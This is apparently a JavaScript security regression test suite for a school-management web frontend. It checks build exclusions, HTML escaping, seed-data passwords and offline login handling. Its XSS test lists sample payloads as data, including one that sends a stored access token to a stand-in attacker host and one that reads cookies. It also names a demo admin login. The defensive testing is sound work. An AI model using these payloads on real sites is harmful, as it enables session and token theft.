/**
 * Frontend Security Regression Test Suite (Priority 1)
 * Covers SEC-01, SEC-05, and SEC-06.
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';

const storage = new Map();
globalThis.localStorage = {
  getItem: key => storage.get(key) ?? null,
  setItem: (key, value) => storage.set(key, String(value)),
  removeItem: key => storage.delete(key),
  clear: () => storage.clear(),
};

globalThis.window = {
  __API_BASE_URL__: '/api/v1',
  location: { hash: '#dashboard' },
  addEventListener() {},
  dispatchEvent() { return true; },
  atob: (str) => Buffer.from(str, 'base64').toString('binary'),
  btoa: (str) => Buffer.from(str, 'binary').toString('base64'),
};

const [{ escapeHtml }, { Storage }, { Auth }, { API, ApiError }] = await Promise.all([
  import('../assets/js/components.js'),
  import('../assets/js/storage.js'),
  import('../assets/js/auth.js'),
  import('../assets/js/api.js'),
]);

test('SEC-01: Production bundle contains no virtual archive chunks or source code leaks', () => {
  const viteConfigContent = fs.readFileSync('vite.config.ts', 'utf8');

  // Verify plugin is restricted to dev server only
  assert.ok(viteConfigContent.includes("apply: 'serve'"), 'Archive plugin must have apply: "serve" to exclude it from production builds');
  assert.ok(viteConfigContent.includes(".endsWith('.sql')"), 'Must exclude .sql files');
  assert.ok(viteConfigContent.includes(".endsWith('.sqlite3')"), 'Must exclude .sqlite3 files');
  assert.ok(viteConfigContent.includes(".endsWith('.db')"), 'Must exclude .db files');
  assert.ok(viteConfigContent.includes("startsWith('.env')"), 'Must exclude .env files');
  assert.ok(viteConfigContent.includes("normalized.startsWith('backend/backups')"), 'Must exclude backend/backups');
  assert.ok(viteConfigContent.includes("process.env.ENABLE_PROJECT_ARCHIVE_DOWNLOAD !== 'true'"), 'Archive endpoints must be disabled by default');

  // Verify components.js has no dynamic import of virtual archive
  const componentsContent = fs.readFileSync('assets/js/components.js', 'utf8');
  assert.ok(!componentsContent.includes("import('virtual:alimaama-project-files')"), 'components.js must not dynamically import virtual archive');

  // Verify production dist/ recursively if dist exists
  if (fs.existsSync('dist')) {
    const walkDist = (dir, rel = '') => {
      const out = [];
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const nextRel = rel ? `${rel}/${entry.name}` : entry.name;
        const full = `${dir}/${entry.name}`;
        if (entry.isDirectory()) out.push(...walkDist(full, nextRel));
        else out.push({ full, rel: nextRel });
      }
      return out;
    };

    const distFiles = walkDist('dist');
    const forbidden = distFiles.filter(({ rel }) =>
      /\.(zip|py|pyc|sql|sqlite|sqlite3|db|bak\d*|pem|key)$/i.test(rel) ||
      /(^|\/)\.env/i.test(rel) ||
      /al-imaama-complete-project|alimaama-project-files|Image_7_783225c4\.markdown/i.test(rel)
    );
    assert.equal(
      forbidden.length,
      0,
      `Found forbidden production artifacts in dist/: ${forbidden.map(f => f.rel).join(', ')}`
    );

    for (const { full, rel } of distFiles) {
      if (/\.(js|css|html|json|map)$/i.test(rel)) {
        const content = fs.readFileSync(full, 'utf8');
        assert.ok(!content.includes('virtual:alimaama-project-files'), `Found virtual import reference in dist/${rel}`);
        assert.ok(!content.includes('_virtual_alimaama-project-files'), `Found virtual module symbol in dist/${rel}`);
        assert.ok(!content.includes('backend/config/settings.py'), `Found backend source reference in dist/${rel}`);
      }
    }
  }
});

test('SEC-05: All ten frontend modules import escapeHtml or enforce safe sanitization', () => {
  const modulesToVerify = [
    'assets/js/attendance.js',
    'assets/js/attendance-history.js',
    'assets/js/marks-history.js',
    'assets/js/results.js',
    'assets/js/payments.js',
    'assets/js/reports.js',
    'assets/js/classes.js',
    'assets/js/subjects.js',
    'assets/js/promotion.js',
    'assets/js/components.js',
  ];

  for (const modPath of modulesToVerify) {
    assert.ok(fs.existsSync(modPath), `Module file must exist: ${modPath}`);
    const code = fs.readFileSync(modPath, 'utf8');
    if (modPath === 'assets/js/components.js') {
      assert.ok(code.includes('export function escapeHtml('), 'components.js must export escapeHtml');
      assert.ok(code.includes('escapeHtml(message)'), 'components.js showToast must escape message');
      assert.ok(code.includes('escapeHtml(title)'), 'components.js openModal must escape title');
    } else {
      assert.ok(code.includes('escapeHtml'), `Module ${modPath} must import and use escapeHtml`);
    }
  }
});

test('SEC-05: escapeHtml safely neutralizes XSS vectors into text entities', () => {
  const xssPayloads = [
    '<script>alert("XSS")</script>',
    '<img src="x" onerror="fetch(\'http://attacker.com/?t=\'+localStorage.getItem(\'alimaama_access_token\'))">',
    '"><svg onload=alert(1)>',
    "' onfocus='alert(document.cookie)' autofocus",
    'Hello & Welcome <User> "Admin" \'Test\'',
  ];

  for (const payload of xssPayloads) {
    const escaped = escapeHtml(payload);
    assert.ok(!escaped.includes('<script>'), `Failed for: ${payload}`);
    assert.ok(!escaped.includes('<img'), `Failed for: ${payload}`);
    assert.ok(!escaped.includes('<svg'), `Failed for: ${payload}`);
    assert.ok(!escaped.includes('"'), `Failed to escape quotes for: ${payload}`);
    assert.ok(!escaped.includes("'"), `Failed to escape single quotes for: ${payload}`);
    assert.ok(!escaped.includes('<'), `Failed to escape < for: ${payload}`);
    assert.ok(!escaped.includes('>'), `Failed to escape > for: ${payload}`);
  }
});

test('SEC-06: Storage seed users do not contain plaintext passwords', () => {
  Storage.init();
  Storage.resetToSeed({ allowDemoSeed: true });
  const seedUsers = Storage.get(Storage.KEYS.USERS, []);
  assert.ok(seedUsers.length > 0, 'Seed users should exist');
  for (const user of seedUsers) {
    assert.equal(user.password, undefined, `User ${user.email} still contains password in storage`);
  }
});

test('SEC-06: Auth.login rejects offline password comparison when backend is unreachable', async () => {
  localStorage.clear();

  // Mock API to simulate network failure (status = 0)
  const origLogin = API.auth.login;
  API.auth.login = async () => {
    throw new ApiError('Failed to fetch', 0);
  };

  try {
    const result = await Auth.login('admin@alimaama.demo', 'Admin123!');
    assert.equal(result.success, false);
    assert.ok(
      result.error.includes('backend server') || result.error.includes('backend'),
      `Expected connectivity error, got: ${result.error}`
    );

    // Verify no authenticated session was forged in storage
    const session = Storage.get(Storage.KEYS.SESSION, null);
    assert.equal(session, null, 'Session must not be created on network failure');
  } finally {
    API.auth.login = origLogin;
  }
});
